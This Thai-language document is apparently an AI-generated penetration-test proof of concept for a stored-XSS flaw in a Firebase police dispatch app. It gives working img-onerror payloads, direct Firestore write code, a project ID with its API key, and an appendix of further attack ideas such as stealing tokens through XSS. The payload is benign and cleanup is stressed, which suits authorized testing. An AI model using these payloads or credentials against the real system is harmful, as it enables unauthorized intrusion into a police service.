**2. ยืนยัน 'จุดที่ไม่ถูก escape' + ชื่อ collection/field ที่ feed เข้า sink จากโค้ดก่อน และเช็ค CSP ไว้ล่วงหน้าเพื่อแปลผลให้ถูก — เปิด Sources หา center191.js และ orders-ui.js, ค้น 'innerHTML'**

```js
// DevTools > Sources: เปิด center191.js, Ctrl+F: innerHTML
// สังเกต pattern เช่น: workspace.innerHTML = `...${call.detail}...${call.title}...` (ไม่มี esc())
// นับการเรียก esc() ในไฟล์ center191.js (คาดว่า = 0) และจดชื่อ collection + ชื่อ free-text field ที่ถูก render
// เทียบ orders-ui.js จุด ...${station}... ที่ interpolate ดิบ
// ตรวจ CSP ของหน้า (สำคัญสำหรับแปลผลตอน onerror ไม่ยิง):
fetch(location.href, {credentials:'include'}).then(r=>console.log('CSP =', r.headers.get('content-security-policy')));
// (ทางเลือก) Network > Firestore Listen channel ตอนเปิด stationInbox เพื่อยืนยันชื่อ collection จริง
```

_ผลที่ควรเห็น:_ ยืนยันว่า center191.js สร้าง workspace.innerHTML จาก field ของสายเข้าโดยไม่เรียก esc() (จำนวน esc() = 0) และทราบชื่อ collection + ชื่อ free-text field จริง. บันทึกว่ามี/ไม่มี CSP (ถ้า null = ไม่มี → onerror น่าจะยิงได้; ถ้ามี script-src เข้ม → onerror อาจถูกบล็อกแม้ sink ไม่ escape)

**3. เลือกช่องทางเก็บ payload ที่ไหลผ่าน code path จริง: ใช้ 'ฟอร์มของแอปเอง' เป็นหลัก (ฟอร์มรับแจ้งสาย 191 / ช่อง note ของ order) ไม่ใช่เขียน Firestore ตรงจาก console เพราะ center191.js จะ render เฉพาะ collection+field ที่มันอ่าน และ incident ใช้ custom id แบบ INC-xxxx (set) ไม่ใช่ auto-id (add) การเขียนตรงอาจเก็บได้แต่ไม่โผล่ใน inbox → false negative**

```js
// ตัดสินใจ: ถ้ามีช่อง free-text ใน UI ที่ตรงกับ field จากขั้นที่ 2 ให้ใช้ UI (ขั้นถัดไป)
// ใช้ console write (ขั้นสำรอง) เฉพาะเมื่อ UI ไม่มีช่องที่ feed sink ตรง ๆ และต้องเขียนลง collection+field เดียวกับที่ sink อ่านเท่านั้น
```

_ผลที่ควรเห็น:_ ได้ข้อสรุปว่าจะเก็บ payload ทางใด โดยช่องทางนั้นต้องเป็นช่องทางที่ 'สิทธิ์ของผู้โจมตีจริงเขียนได้' และ 'center191.js อ่านไป render' จริง

**4. [วิธีหลัก] เก็บ payload ทดสอบแบบไม่อันตรายผ่านฟอร์มของแอป: สร้าง incident/สาย 191 ทดสอบ หรือ order ทดสอบ 1 รายการ วาง marker+payload ลงช่อง free-text (รายละเอียดผู้แจ้ง / หัวข้อเหตุ / note). payload เป็น local marker ไม่ดึง cookie ไม่ส่งข้อมูลออก**

```js
// วางสตริงนี้ลงในช่อง free-text ของฟอร์ม (พิมพ์/วางใน UI):
TEST-F08 <img src=x onerror="document.title='XSS-F08-FIRED';console.log('XSS-F08 fired @ '+document.domain)">
// ตั้งชื่อ/หัวข้อ record ให้ขึ้นต้น 'TEST-F08' เพื่อให้ตามลบทีหลังได้ง่าย
// ถ้าต้องการภาพชัดสำหรับ screenshot ใช้ onerror=alert(document.domain) แทนได้ (benign เช่นกัน)
```

_ผลที่ควรเห็น:_ บันทึก record ทดสอบสำเร็จ ได้ id (เช่น INC-xxxxxx). จด id + collection + เวลาไว้สำหรับ cleanup. ยังไม่ต้องสนใจว่าทำงานหรือยัง — ไปยืนยันตอน render

**5. [ขั้นสำรอง ถ้า UI ไม่มีช่องที่ feed sink] เขียน record ทดสอบผ่าน console ลง collection+field 'เดียวกับที่ยืนยันในขั้นที่ 2' เท่านั้น ใส่ marker _pocF08:true. เขียนเฉพาะเอกสารทดสอบของตัวเอง**

```js
const db = firebase.firestore();
const MARKER = 'TEST-F08-' + Date.now();
const onerr = "document.title='XSS-F08-FIRED';console.log('XSS-F08 fired @ '+document.domain)";
const payload = MARKER + ' <img src=x onerror="' + onerr + '">';
// แทน <COLLECTION>/<FREE_TEXT_FIELD>/<SCOPE_FIELD> ด้วยค่าที่ยืนยันในขั้นที่ 2 (ต้องตรงเป๊ะ มิฉะนั้น sink ไม่อ่าน)
// หาก app กรองด้วย id แบบ INC-... ให้ใช้ .doc('INC-TESTF08').set(...) แทน .add(...) เพื่อให้โผล่ใน inbox
const ref = await db.collection('<COLLECTION>').add({
  '<FREE_TEXT_FIELD>': payload,
  '<SCOPE_FIELD>': '<TEST_STATION_OR_UNIT>',  // ให้ตรงกับ field ขอบเขตที่ center191 ใช้กรอง
  _pocF08: true,
  createdAt: firebase.firestore.FieldValue.serverTimestamp()
});
console.log('TEST doc id =', ref.id);
window._pocRef = ref;  // เก็บไว้ read-back + cleanup
```

_ผลที่ควรเห็น:_ ได้ doc id. ถ้า permission-denied = rules บล็อกการเขียนของสิทธิ์นี้ (เรื่อง rules ไม่ใช่ encoding — ให้กลับไปใช้ช่องทาง UI ที่สิทธิ์ผู้โจมตีจริงเขียนได้). ถ้าสำเร็จแต่ภายหลังไม่โผล่ใน inbox = อาจเขียนผิด collection/field/id (ดู falsePositiveNotes)

**6. ยืนยันว่า payload ถูกเก็บ 'ดิบ' (verbatim) ใน Firestore จริง — อ่านย้อนด้วย 'authenticated SDK' เป็นหลัก (ไม่ใช่ REST) เพราะ read ผ่าน SDK ใช้ token ของบัญชีทดสอบที่มีสิทธิ์อ่าน record ตัวเองแน่นอน**

```bash
// หลัก (เชื่อถือได้): อ่านกลับด้วย SDK ที่ login อยู่
const snap = await (window._pocRef ? window._pocRef.get()
  : firebase.firestore().collection('<COLLECTION>').doc('<TEST_DOC_ID>').get());
console.log('stored verbatim =', JSON.stringify(snap.data()));
// (ทางเลือก) cross-check ด้วย REST — ระวัง: ไม่ส่ง Authorization = unauthenticated; ถ้า read rules ต้อง auth จะได้ 403
// curl -s "https://firestore.googleapis.com/v1/projects/police-rtm62-cr/databases/(default)/documents/<COLLECTION>/<TEST_DOC_ID>?key=AIzaSyAjLO8ryp2-UM7_dLJ9KbPCsNYzk_f-HSc"
```

_ผลที่ควรเห็น:_ ค่า field มี string `<img src=x onerror=...>` ครบตามที่ใส่ (ไม่ถูกตัด/ไม่ถูก encode ตอนเก็บ) = storage เก็บดิบ ภาระการป้องกันจึงอยู่ที่ output encoding ฝั่ง render. หมายเหตุ: REST ที่ได้ 403/permission-denied 'ไม่ได้' แปลว่าไม่ถูกเก็บ — มันแค่หมายถึง anon อ่านไม่ได้ (ดู falsePositiveNotes)

**7. Trigger: เปิดดู record ทดสอบในมุม 'เหยื่อ' — เปิด stationInbox / หน้ารับแจ้งสาย 191 (center191.js) หรือ deep link ?o=<incidentId> / ?k=<orderId> ด้วยบัญชีสิทธิ์สูง (หรือบัญชีเดิมถ้ามีบัญชีเดียว) ให้ center191.js render record นั้น**

```js
// ตั้ง baseline ก่อนเพื่อสังเกตการเปลี่ยนแปลง
document.title = 'baseline';
// เปิด URL มุมเหยื่อ เช่น:
//   https://police-rtm62-cr.web.app/?o=<TEST_INCIDENT_ID>
// หรือกดเข้าหน้า stationInbox ที่แสดงสายเข้าของสถานีทดสอบ
// ถ้า render จาก realtime snapshot ให้ refresh/รอ listener อัปเดตก่อน เพื่อเลี่ยงค่าค้างเก่า
```

_ผลที่ควรเห็น:_ หน้าจอโหลด record ทดสอบขึ้นมาใน inbox/รายละเอียด — ไปตรวจผลแบบชี้ขาดในขั้นถัดไป

**8. ตัดสินผลแบบชี้ขาดด้วยการตรวจ DOM (ไม่ใช่แค่ดูว่ามี alert เด้ง): เช็คว่า payload กลายเป็น element จริง (ไม่ถูก escape = ช่องโหว่ sink) หรือเป็นข้อความตัวอักษร (ถูก escape = ปลอดภัย) และเช็ค marker ว่า onerror ทำงาน พร้อมอ้างอิงผล CSP จากขั้นที่ 2**

```js
// 1) ถูกใส่เป็น element จริงหรือไม่ (>0 = ไม่ถูก escape = sink เสี่ยง)
console.log('img injected =', document.querySelectorAll('img[src="x"]').length);
// 2) หรือถูก escape เป็นข้อความ (true = ปลอดภัย เห็น <img...)
console.log('escaped as text =', document.body.innerHTML.includes('<img'));
// 3) onerror ยิงจริงไหม
console.log('title now =', document.title);   // 'XSS-F08-FIRED' = ยิงสำเร็จ
// แปลผลประกอบ CSP: ถ้า img injected>0 แต่ title ไม่เปลี่ยน และขั้นที่ 2 พบ CSP เข้ม = sink ยังเป็นบั๊ก (CSP แค่บรรเทา)
```

_ผลที่ควรเห็น:_ อ่านผลเทียบ vulnerableResult / safeResult ด้านล่าง

**9. [บังคับ] Cleanup: ลบ record ทดสอบทันทีหลังเก็บหลักฐาน คืน document.title และตรวจซ้ำว่า record หายแล้ว; เตรียม fallback หากลบไม่ได้**

```js
// พยายามลบด้วย SDK ก่อน
try {
  await firebase.firestore().collection('<COLLECTION>').doc('<TEST_DOC_ID>').delete();
  const chk = await firebase.firestore().collection('<COLLECTION>').doc('<TEST_DOC_ID>').get();
  console.log('exists after delete =', chk.exists);   // ควรได้ false
} catch (e) {
  console.warn('delete blocked (อาจเป็น rules) =', e.code);
  // fallback: ปิด/ยกเลิก record ผ่าน flow ปกติของแอป (UI) หรือแจ้ง admin/อาจารย์ให้ลบ
}
document.title = 'baseline';
```

_ผลที่ควรเห็น:_ exists after delete = false — ระบบจริงกลับสภาพเดิม. ถ้าลบด้วยสิทธิ์ตัวเองไม่ได้ (permission-denied) ให้ยกเลิก/ปิด record ผ่าน UI ตาม flow ปกติ หรือแจ้ง admin/อาจารย์ให้ลบ แล้วยืนยันว่าไม่มี record 'TEST-F08' ค้างใน inbox/collection


**❌ ผลเมื่อมีช่องโหว่:** ช่องโหว่จริง: หลังเปิดดูในมุมเหยื่อ — document.querySelectorAll('img[src="x"]').length > 0 (payload ถูกสร้างเป็น <img> element จริง = ไม่ถูก escape) และ/หรือ document.title กลายเป็น 'XSS-F08-FIRED' หรือมี log 'XSS-F08 fired @ police-rtm62-cr.web.app' ใน console (ถ้าใช้ alert จะเห็น dialog แสดง origin). แม้ onerror ไม่ยิงเพราะ CSP แต่ถ้า <img> ถูกสร้างเป็น element จริง (img injected > 0, escaped as text = false) ก็ยังนับเป็นช่องโหว่ sink (CSP เป็นแค่การบรรเทา ยังต้องแก้ encoding). แปลว่า free-text ที่เก็บไว้ถูก render เป็น HTML/สคริปต์ในเบราว์เซอร์ของผู้มีสิทธิ์สูง = Stored XSS

**✅ ผลเมื่อปลอดภัย:** ปลอดภัย: บน inbox/รายละเอียดเห็น '<img src=x onerror=...>' เป็น 'ข้อความตัวอักษร' (literal) ไม่ใช่ element; document.body.innerHTML.includes('<img') = true; document.querySelectorAll('img[src="x"]').length = 0 (ไม่มี element ใหม่); document.title ไม่เปลี่ยน; ไม่มี log/alert. การถูกปฏิเสธด้วย permission-denied / HTTP 403 ตอน 'เขียน' = ช่องทางเก็บ payload นั้นถูกบล็อก (secure เฉพาะ path นั้นในแง่ rules — ไม่ได้พิสูจน์ว่า encoding ถูกต้อง ยังต้องทดสอบ path ที่ผู้โจมตีจริงเขียนได้). การถูกปฏิเสธด้วย 403 ตอน 'อ่านย้อน REST' ไม่นับเป็นผลปลอดภัยของ F-08 (เป็นเรื่อง read rules ของ anon ไม่ใช่ encoding)

**หลักฐานที่ต้องเก็บ:**
- Screenshot โค้ด center191.js ช่วงที่ตั้ง workspace.innerHTML จาก field ของสายเข้าโดยไม่มี esc() (และผล Ctrl+F esc() = 0 ครั้งในไฟล์)
- ผล console: CSP = <ค่า header> (จากขั้นที่ 2) เพื่อใช้แปลผลกรณี onerror ไม่ยิง
- Screenshot console: img injected = <จำนวน>, escaped as text = false, title now = 'XSS-F08-FIRED' (หรือ dialog alert ที่โชว์ origin)
- ผล SDK read-back (stored verbatim) ที่แสดง payload ถูกเก็บดิบใน field (บันทึกเป็นข้อความหรือภาพ); ถ้าใช้ REST cross-check ให้แนบคู่กัน
- doc id + collection ของ record ทดสอบ + timestamp ก่อน/หลังลบ (exists after delete = false หรือหลักฐาน fallback ปิดผ่าน UI/แจ้ง admin) เป็นหลักฐานว่า cleanup แล้ว
- PII: ทดสอบด้วยสถานี/record 'ทดสอบ' เท่านั้น — อย่าแคปจอที่มีสายจริง/ชื่อ-เบอร์-เลขบัตร ปชช.; ถ้ามีข้อมูลจริงปนให้เบลอ; อย่าแคป session cookie / token / Authorization header; ถ้าใช้ Burp ให้ซ่อน header เหล่านี้

**🧹 การคืนค่า (Cleanup):** บังคับทำ (PoC นี้มีการเขียนข้อมูล): (1) ลบ record ทดสอบทุกตัวด้วย firebase.firestore().collection('<COLLECTION>').doc('<TEST_DOC_ID>').delete() แล้วยืนยัน exists=false; ถ้าใช้ marker _pocF08:true ให้ query หาแล้วลบให้ครบ. (2) ถ้า delete ถูก rules ปฏิเสธ (บัญชีสิทธิ์ต่ำอาจลบ incident ตัวเองไม่ได้) ให้ยกเลิก/ปิด record ผ่าน flow ปกติของแอป (UI) หรือแจ้ง admin/อาจารย์ให้ลบ — ต้องไม่ให้ค้างใน inbox/สถานะงาน. (3) คืน document.title และ refresh หน้า. (4) ห้ามปิด/แก้/ลบ audit log ที่ระบบเขียนเองเกี่ยวกับการทดสอบ — ให้แจ้งอาจารย์ว่ามี record 'TEST-F08' ในช่วงเวลาใดเพื่อการตรวจย้อนหลัง. (5) ห้ามแตะ record ของผู้อื่น ห้ามลบข้อมูลจริง ห้าม bulk delete

**⚠️ กับดัก False-Positive/Negative:** ["อย่าสรุป 'ปลอดภัย' เพียงเพราะ alert/onerror ไม่เด้ง: ถ้ามี Content-Security-Policy บล็อก inline handler, onerror จะไม่ยิงแม้ sink ไม่ถูก escape. ตัวชี้ขาดคือ DOM — ถ้า <img> ถูกสร้างเป็น element จริง (img injected>0, escaped as text=false) ก็ยังเป็นช่องโหว่ (CSP แค่บรรเทา ต้องแก้ encoding). จึงต้องเช็ค CSP header ไว้ก่อน (ขั้นที่ 2) เพื่อแปลผลให้ถูก","อย่าสรุป 'ปลอดภัย' เพราะ 'มองไม่เห็นรูป': <img src=x> โหลดล้มเหลวเสมอและไม่โชว์รูป แต่ onerror ยังทำงาน — ต้องดู DOM/title/console ไม่ใช่ดูว่ามีรูปโผล่ไหม","อย่าสรุป 'ปลอดภัย' เพราะเขียนไม่ได้ (permission-denied): นั่นคือผลของ rules บน path นั้น ไม่ได้แปลว่า encoding ถูกต้อง. ให้ลองเก็บ payload ผ่านช่องทางที่สิทธิ์ของผู้โจมตีจริงเขียนได้ (ฟอร์มรับแจ้งสาย 191 ที่อาจเปิดกว้าง หรือ field order ที่ตัวเองแก้ได้)","TRAP ของ REST read-back: curl ที่ไม่ส่ง Authorization = คำขอแบบ unauthenticated; ถ้า read rules ต้อง auth จะได้ 403 ทั้งที่ payload ถูกเก็บจริง → false 'ไม่ถูกเก็บ'. ให้ใช้ SDK read-back (ขั้นที่ 6) ที่ login อยู่เป็นหลัก, REST เป็นแค่ cross-check","TRAP wrong-collection/field/id: การเขียนตรงจาก console ด้วย .add() สร้าง auto-id และอาจลงผิด collection/field ที่ center191.js ไม่ได้อ่าน → เก็บได้แต่ไม่โผล่ใน inbox = false negative. incident ใช้ custom id แบบ INC-DDU19Z (set) และ app อาจกรองด้วย id/scope — ให้ใช้ UI form หรือ .doc('INC-TESTF08').set() และลง field/scope ให้ตรงกับที่ sink อ่าน","field-name mismatch ของ scope: users ใช้ station/unitId/unitCode แต่ incident/order/call อาจใช้ชื่อ field ขอบเขตต่างกัน — ถ้าใส่ scope ผิด field อาจมองไม่เห็น record ในมุมเหยื่อ (ดูเหมือน 'ไม่ทำงาน') ทั้งที่เป็นเรื่อง visibility ไม่ใช่ encoding","อย่าสรุป 'ช่องโหว่' จาก payload ที่คุณพิมพ์ลง Elements/console เองโดยตรง — ต้องมาจากข้อมูลที่ถูก 'เก็บลง Firestore แล้วอ่านกลับมา render' เท่านั้นจึงนับเป็น stored XSS","หน้าอื่นที่ใช้ esc() แล้ว (orders-ui.js 44 จุด, deputy-live.js 14 จุด) ดู 'ปลอดภัย' เฉพาะหน้า — ต้องทดสอบ sink จริงคือ center191.js/stationInbox และจุด ${station} ดิบใน orders-ui.js ไม่ใช่เหมารวมทั้งแอป","Firestore realtime snapshot อาจ render ช้า/ค้างค่าเก่า: ถ้าเปิดดูแล้วยังเป็นค่าก่อนหน้า ให้ refresh/รอ listener อัปเดตก่อนตัดสินผล"]

**🛠️ เชื่อมกับการแก้ไข:** แก้ที่ 'output encoding' เป็นหลัก (บังคับ): (1) center191.js ต้องไม่สร้าง innerHTML จาก free-text ของสายเข้าดิบ — ใช้ textContent/createTextNode หรือส่งทุกค่าที่ผู้ใช้ควบคุมผ่าน esc() ก่อน interpolate ทุกจุด (ปัจจุบันเรียก esc() 0 ครั้ง). (2) orders-ui.js แก้จุด ${station} และ free-text อื่นที่ยัง interpolate ดิบให้ผ่าน esc(). (3) รวมศูนย์เป็น render helper ที่ escape by default + เพิ่ม lint/CI grep ห้ามรูปแบบ innerHTML = ที่มี template literal ของตัวแปร untrusted. Defense-in-depth: (4) เพิ่ม Content-Security-Policy เข้มงวดผ่าน firebase.json headers (script-src 'self'; object-src 'none'; base-uri 'none'; ไม่มี 'unsafe-inline') เพื่อตัด inline handler แม้มี bug หลุด. (5) firestore.rules เป็นด่านเสริม (ไม่ใช่ตัวแก้ XSS): จำกัดผู้เขียน incident/call/order ตาม NFR-21 (ผูก station/role), validate ความยาว/รูปแบบ free-text field และปฏิเสธการเขียนที่ผู้สร้างอยู่นอกขอบเขต เพื่อลดพื้นผิวการฝัง payload — แต่การแก้ encoding คือสิ่งที่ปิดช่องโหว่จริง

**📝 บันทึกจากการรีวิว (adversarial):** สิ่งที่แก้ (adversarial review):\n1) การยืนยัน 'เก็บดิบ' — เปลี่ยนวิธีหลักจาก curl REST (unauthenticated) มาเป็น authenticated SDK read-back (ref.get()). เหตุผล: REST ที่ไม่ส่ง Authorization เป็น anon; ถ้า read rules ต้อง auth จะได้ 403 ทั้งที่ payload ถูกเก็บ → false 'ไม่ถูกเก็บ'. คง REST ไว้เป็น cross-check พร้อมเตือน trap. (แก้ประเด็น auth token handling)\n2) ช่องทางเก็บ payload — เลื่อน 'ฟอร์มของแอปเอง' เป็นวิธีหลัก และลดการเขียนตรงจาก console เป็นขั้นสำรองพร้อมคำเตือน. เหตุผล: center191.js render เฉพาะ collection+field ที่มันอ่าน; การ .add() auto-id ลง collection/field ที่เดา หรือ id ไม่ตรงสคีม INC-... อาจเก็บได้แต่ไม่ไหลถึง sink = false negative. (แก้ completeness + false positive)\n3) CSP — เพิ่มขั้นอ่าน Content-Security-Policy response header ล่วงหน้า เพื่อแปลผลกรณี onerror ไม่ยิงให้ถูก (มี element จริง + CSP = ยังเป็นบั๊ก; ไม่ execute + ไม่มี CSP = น่าจะ escape จริง). (แก้ vulnerable-vs-safe logic)\n4) Cleanup — เพิ่ม fallback เมื่อ delete() โดน permission-denied (incident อาจลบด้วยสิทธิ์ต่ำไม่ได้): ปิด/ยกเลิกผ่าน UI หรือแจ้ง admin/อาจารย์ พร้อม try/catch และยืนยัน exists=false. (แก้ safety — เดิมสมมติว่าลบได้เสมอ)\n5) False positives — เพิ่ม trap: (default) DB + unauthenticated REST, wrong-collection/field/auto-id, field-name mismatch ของ scope (station vs unitId vs unitCode ระหว่าง users กับ incident/order), คง snapshot-cache staleness.\n6) ตรรกะผล — ย้ำว่า 403 ตอน 'เขียน' = secure เฉพาะ rules path นั้น (ไม่ใช่พิสูจน์ encoding) และ 403 ตอน 'อ่าน REST' ไม่นับเป็น safeResult ของ F-08.\n7) Confidence — ปรับ overall exploitability เป็น medium: 'sink ไม่ถูก escape' สูงจากโค้ด แต่การ execute ขึ้นกับ CSP และยังไม่ยืนยันว่า free-text ที่ผู้แจ้งสาย 191 ภายนอกควบคุมได้ไหลถึง sink ของ center191 จริงจากหลักฐาน client ล้วน.\nคงไว้: payload benign (เปลี่ยน title + console.log, ไม่อ่าน cookie ไม่ exfil), การตั้งชื่อ TEST-F08, และหลักการเก็บเฉพาะ record ทดสอบของตัวเอง. เอกสารนี้เป็น PoC อ้างอิง — ไม่ได้รัน/ยิงใส่ระบบจริงใด ๆ

---

## ภาคผนวก — ข้อสังเกตเรื่องความครบถ้วน (Completeness Critic)

รายการนี้จาก agent ที่ตรวจว่า "มีอะไรตกหล่น" — ยังไม่ยืนยัน เป็นหัวข้อให้ทดสอบเพิ่ม

### ช่องว่าง/สิ่งที่อาจตกหล่น (Gaps)
- [Storage] Firebase Cloud Storage (storage.rules) ของ bucket รูปภาพไม่อยู่ในขอบเขต (section 2.1 ระบุแค่ Firestore+Auth) และไม่มี PoC เลย — collection `photos` เกือบแน่ว่าชี้ไปไฟล์จริงใน Cloud Storage (`police-rtm62-cr.appspot.com`/`.firebasestorage.app`) ที่มีไฟล์กฎแยกต่างหาก ภาพที่เกิดเหตุ/ผู้แจ้ง/หลักฐานเป็นข้อมูลอ่อนไหวสูงสุด ต้องยืนยันว่าใช้ Storage หรือไม่ แล้วทดสอบ read/list/write ข้ามสถานีและแบบไม่ล็อกอิน
- [ช่องโหว่ในตัวแก้ – photos] กฎที่เสนอ `match /photos/{id} { allow read: if signedIn() }` เปิดให้ผู้ล็อกอินทุกคน (รวม PATROL ต่างสถานีและบัญชีที่ยัง active:false) อ่าน 'ทุกรูปทั้งจังหวัด' ไม่ผูก station = ยังละเมิด NFR-21 การ 'แก้' F-01 จึงไม่ปิดการรั่วของรูป ต้อง scope ตาม station/เจ้าของเคสและมี PoC ยืนยัน
- [ช่องโหว่ในตัวแก้ – orders/incidents] F-07 อ้างว่าแก้โดย 'บังคับผ่าน Firestore rules ตาม F-01' แต่ firestore.rules ที่เสนอ **ไม่มี match block สำหรับ orders/incidents เลย** และ section 4.2 ก็ไม่ลิสต์ collection นี้ ทั้งที่ F-01/F-07 อ้างถึง `orders`/`INC-...` เอกสารเหตุ/คำสั่งจะตก default-deny (แอปพัง) หรือชื่อ collection จริงไม่ถูกครอบ ต้องระบุชื่อ collection ของเหตุ/คำสั่งให้ชัด เขียนกฎ read/write ผูก station และทำ PoC จริง
- [NFR-21 PII] เงื่อนไข 'DEPUTY_CMDR เห็นทั้งจังหวัดแต่เฉพาะนามเรียกขาน ไม่เห็น PII เต็ม' ไม่ถูกบังคับและไม่มี PoC — Firestore rules เป็นระดับเอกสาร (อ่านได้ทั้ง doc หรือไม่ได้เลย) redact ราย field ไม่ได้ กฎที่เสนอให้ `isProvinceWide()` (รวม DEPUTY_CMDR) อ่าน users/roster/audit เต็มทุกฟิลด์ ต้องแยกฟิลด์อ่อนไหวไป subcollection หรือ Cloud Function projection และมี PoC ตรวจว่า DEPUTY ดึง PII เต็มได้หรือไม่
- [Unit granularity] โมเดลบทบาทระบุ PATROL_MOBILE ควรเห็น 'เฉพาะหน่วย/คันของตน' (แคบกว่าสถานี) แต่ทั้ง PoC และกฎที่เสนอ scope แค่ระดับ station (canReadStation) ไม่ลงถึง unitId/unitCode PATROL จึงอ่านข้อมูลทุกหน่วยในสถานีตนได้ ไม่มี finding/test ครอบ granularity นี้
- [Auth provider scope] ไม่มี PoC ว่า Firebase Auth จำกัดผู้ล็อกอินหรือไม่ — รองรับ Google Sign-In ถ้าไม่จำกัดโดเมน (authorized domains/hd) บัญชี Google ส่วนตัวใดก็ได้ token ทำให้ `signedIn()` ไม่ใช่กำแพงจริง (ภายใต้กฎที่เสนอ บัญชีสุ่มที่ยัง active:false ยังอ่าน photos/inviteCodes/config ที่ตั้ง `signedIn()` ได้ก่อนถูกอนุมัติ)
- [inviteCodes] F-05 ครอบแค่ 'ออกรหัสข้ามสถานี' แต่ไม่ทดสอบการ 'อ่าน/เก็บเกี่ยว' รหัสที่ยัง valid (กฎที่เสนอ `read: if signedIn()` = ผู้ล็อกอินทุกคนอ่านรหัสทุกสถานี; และถ้าต้องอ่านก่อนมีบัญชีจะถูกคลายเป็นสาธารณะ), ความคาดเดาได้/ความยาวของรหัส, การใช้ซ้ำ, วันหมดอายุ — ล้วนเป็นเงื่อนไขนำสู่การสมัครโดยมิชอบ
- [App Check] ถูกพูดถึงเป็นแค่ข้อเสนอ defense-in-depth ไม่มี finding/PoC ยืนยันว่า 'ไม่ได้เปิด' การไม่มี App Check คือต้นเหตุที่ให้ยิง Firestore/Storage/Auth จากสคริปต์นอกแอปได้ (หนุน F-03) ควรมีการทดสอบยืนยันว่าไม่บังคับ attestation
- [Auth enumeration/rate-limit] ไม่มี PoC ชั้น Firebase Auth: email/username enumeration ผ่าน Identity Toolkit REST (`accounts:createAuthUri`/`signInWithPassword` คืน error ต่างกันสำหรับบัญชีมี/ไม่มี), การไม่มี CAPTCHA/rate-limit บน login (credential stuffing), และการสแปม password-reset (`sendOobCode`) ชั้นนี้ไม่เกี่ยวกับ firestore.rules จึงถูกมองข้ามทั้งหมด
- [Session/token lifecycle] ไม่มี PoC ว่า active:false และ mustChangePassword บังคับฝั่งเซิร์ฟเวอร์จริงหรือไม่ — ID token อายุ ~1 ชม. ทำให้บัญชีที่เพิ่งถูกปิด (active:false) ยังเข้าถึง Firestore ได้จน token หมดอายุ (ไม่มี token revocation); mustChangePassword:true เป็นการบังคับที่ UI เท่านั้น ผู้ใช้ยิง Firestore ตรงข้ามหน้าเปลี่ยนรหัสได้ กฎที่เสนอ `isActive()` ช่วยบางส่วนแต่ยังไม่ครอบ token ที่ค้าง
- [XSS→token theft chain] F-08 หยุดที่ 'สคริปต์รันได้' ไม่ต่อยอดว่า Firebase เก็บ refresh/ID token ใน IndexedDB (`firebaseLocalStorageDb`) ซึ่ง JS ในหน้าอ่านได้ → XSS = ขโมย token = ยึดบัญชีถาวร และไม่ประเมินการ 'ไม่มี CSP' ที่ปล่อยให้สคริปต์ที่ฝังรันได้เต็มที่
- [Reflected/DOM XSS] F-07 มอง `?o=`/`?k=` เป็นแค่ read-IDOR และ F-08 มองเป็น stored เท่านั้น ไม่มี PoC กรณีค่าพารามิเตอร์ใน URL (ที่แชร์ในกลุ่ม LINE) ถูก reflect ลง innerHTML แบบดิบ = reflected/DOM XSS ที่ไม่ต้องเขียนลงฐานข้อมูลเลย ยิงใส่ผู้รับลิงก์ได้ทันที
- [Security headers/clickjacking] ไม่มี finding เรื่อง HTTP response headers — Firebase Hosting ค่าเริ่มต้นไม่ตั้ง Content-Security-Policy, X-Frame-Options/frame-ancestors, Referrer-Policy, HSTS เสี่ยง clickjacking บนปุ่มสั่งการและทำให้ XSS (F-08) ไม่มีด่านที่สอง
- [Business logic/integrity] ไม่มี PoC เรื่องสถานะเคส/คำสั่ง (open→closed→reopened, การ (re)assign, การ ack) และ 'การปลอม timestamp/ฟิลด์ตอน create' — กฎ audit ที่เสนอผูกแค่ `uid==request.auth.uid` ไม่ได้บังคับ `ts==request.time` หรือ validate action/target จึงยัง backdate/ปลอมเนื้อหา audit ตอนสร้างได้ (ปิด update/delete ได้จริง แต่ create ยังปลอมได้)
- [list vs get & realtime] ไม่มี PoC แยกสิทธิ์ `get` (เอกสารเดียว) ออกจาก `list` (query ทั้ง collection) ซึ่ง Firestore แยกกัน และไม่ทดสอบ `onSnapshot` ดักฟัง real-time (เช่นฟีดเหตุสด) ที่ขยายผล read-IDOR อย่างมาก
- [Collection coverage] PoC ที่ยิงจริงครอบแค่ `users` (B2/B1) และ `audit` (B4) เท่านั้น ยังขาดการทดสอบ read ข้ามสถานีรายตัวของ roster, forcePlan, forceMonths, teamRoster, inviteCodes, photos, config และขาดการทดสอบ 'write ข้ามสิทธิ์' ไป collection อื่นนอกจาก users/inviteCodes
- [PoC element gaps] F-05 ในรายงานไม่มี 'ขั้นตอนพิสูจน์' เลย; checklist ส่วน B มีแค่ B1–B4 (ครอบ F-03/F-01/F-02/F-04) ไม่มีสเต็ปลงมือจริงสำหรับ F-05/F-07/F-08; ไม่มี mapping เป็น CWE/OWASP-API รายข้อ (มีแค่ OWASP A01 รวม ๆ); ไม่มีตารางบัญชีทดสอบที่ต้องใช้ (กี่บัญชี/กี่สถานี/กี่บทบาทเพื่อพิสูจน์ same-station vs cross-station); PoC F-01/B2 ใช้ `limit(50)` ควรลดเป็น `limit(1)` ให้ตรง RoE 'ดึงเท่าที่จำเป็น'
- [Scope & process] ขอบเขต (2.1) ไม่รวม Cloud Storage และไม่ระบุชื่อ collection ของเหตุ/คำสั่ง (orders/incidents); ลำดับ finding ข้าม F-06 (F-05→F-07) ควรยืนยันว่ามี F-06 ที่ตกหล่นหรือเป็นช่องว่างการนับ; และยังไม่มีขั้น 'ขอไฟล์ firestore.rules + storage.rules ที่ deploy จริง' จาก Firebase console/CLI (โดยได้รับอนุญาต) มาเป็น ground truth เพื่อ static review เทียบกับผล black-box

### การทดสอบเพิ่มเติมที่แนะนำ (Additional Tests)
